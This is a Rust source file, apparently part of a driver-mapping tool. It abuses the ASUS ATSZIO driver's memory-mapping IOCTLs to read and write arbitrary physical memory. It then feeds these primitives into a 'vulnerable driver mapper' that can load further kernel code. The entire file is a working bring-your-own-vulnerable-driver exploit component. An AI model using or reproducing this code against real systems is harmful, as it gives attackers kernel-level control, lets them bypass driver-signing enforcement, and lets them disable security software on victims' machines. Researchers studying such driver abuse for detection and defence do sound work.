use std::{io, ptr};
use windows_sys::Win32::Foundation::HANDLE;
use winkernl_rs::sys::{PAGE_SIZE, PVOID};
use x86_64::PhysAddr;
use crate::driver::{DeviceDriver, WinDriver};
use crate::DriverMap;
use crate::idrv::new_driver;
use crate::mapper::{TypeOfRw, VulnDriverMap};
use crate::mapper::err::MapErr;
use crate::mapper::execute::ExecuteMode;

const IOCTL_MAP: u32 = 0x8807200C;
const IOCTL_UNMAP: u32 = 0x88072010;

const SYM_NAME: &str = "\\\\.\\ATSZIO";
#[repr(C, align(16))]
#[derive(Debug, Copy, Clone)]
pub struct AtszioPhysicalMemoryInfo {
    pub unused_0: usize,
    pub section_handle: HANDLE,
    pub view_size: u32,
    pub padding_0: u32,
    pub offset: u64,
    pub mapped_base_address: PVOID,
}

impl Default for AtszioPhysicalMemoryInfo {
    fn default() -> Self {
        Self {
            unused_0: 0,
            section_handle: 0 as HANDLE,
            view_size: 0,
            padding_0: 0,
            offset: 0,
            mapped_base_address: ptr::null_mut(),
        }
    }
}

pub struct AsusDriver;

impl AsusDriver {
    pub fn unmap(&self, driver: &DeviceDriver, mapped: PVOID, handle: HANDLE) -> Result<(), io::Error> {
        let mut req = AtszioPhysicalMemoryInfo {
            section_handle: handle,
            mapped_base_address: mapped,
            ..Default::default()
        };
        unsafe {
            let raw = &raw mut req;
            driver.ioctl_t(IOCTL_UNMAP, Some(&mut *raw), Some(&mut *raw))?;
        }
        Ok(())
    }

    pub fn map_memory<F: FnOnce(&mut [u8]) -> Result<(), io::Error>>(&self, driver: &DeviceDriver, pa: PhysAddr, size: usize, cb: F) -> Result<(), io::Error> {
        let page_base = pa.as_u64() & !(PAGE_SIZE as u64 - 1);
        let offset = pa.as_u64() - page_base;
        let map_size = (offset + size as u64) as usize;

        let mut req = AtszioPhysicalMemoryInfo {
            offset: page_base,
            view_size: map_size as u32,
            ..Default::default()
        };
        unsafe {
            let raw = &raw mut req;
            driver.ioctl_t(IOCTL_MAP, Some(&mut *raw), Some(&mut *raw))?;
        }
        let result = unsafe {
            let src_ptr = (req.mapped_base_address as *mut u8).add(offset as usize);
            let buf = core::slice::from_raw_parts_mut(src_ptr, size);
            cb(buf)
        };
        let unmap_res = self.unmap(driver, req.mapped_base_address, req.section_handle);
        result.and(unmap_res)
    }

    pub fn read_physical_memory(&self, driver: &DeviceDriver, pa: PhysAddr, buf: &mut [u8]) -> Result<(), io::Error> {
        self.map_memory(driver, pa, buf.len(), |mapped_buf| {
            buf.copy_from_slice(mapped_buf);
            Ok(())
        })
    }

    pub fn write_physical_memory(&self, driver: &DeviceDriver, pa: PhysAddr, buf: &[u8]) -> Result<(), io::Error> {
        self.map_memory(driver, pa, buf.len(), |mapped_buf| {
            mapped_buf.copy_from_slice(buf);
            Ok(())
        })
    }

    pub fn new(svc_name: &str, path: &str) -> Result<WinDriver, io::Error> {
        new_driver(SYM_NAME, svc_name, path)
    }

    pub fn create_vuln_mapper<'a>(drv_path: String, driver: &'a WinDriver, execute_mode: ExecuteMode<'a, Self>, free_on_drop: bool) -> Result<VulnDriverMap<'a, Self>, MapErr<io::Error>> {
        VulnDriverMap::new(Self, drv_path, driver.device_ctrl(), execute_mode, free_on_drop)
    }
}


impl DriverMap for AsusDriver {
    type E = io::Error;
    fn type_of_rw(&mut self) -> TypeOfRw {
        TypeOfRw::Physical
    }
    fn read_memory(&mut self, driver: &DeviceDriver, address: u64, buf: &mut [u8]) -> Result<(), Self::E> {
        self.read_physical_memory(driver, PhysAddr::new(address), buf)
    }

    fn write_memory(&mut self, driver: &DeviceDriver, address: u64, buf: &[u8]) -> Result<(), Self::E> {
        self.write_physical_memory(driver, PhysAddr::new(address), buf)
    }
}
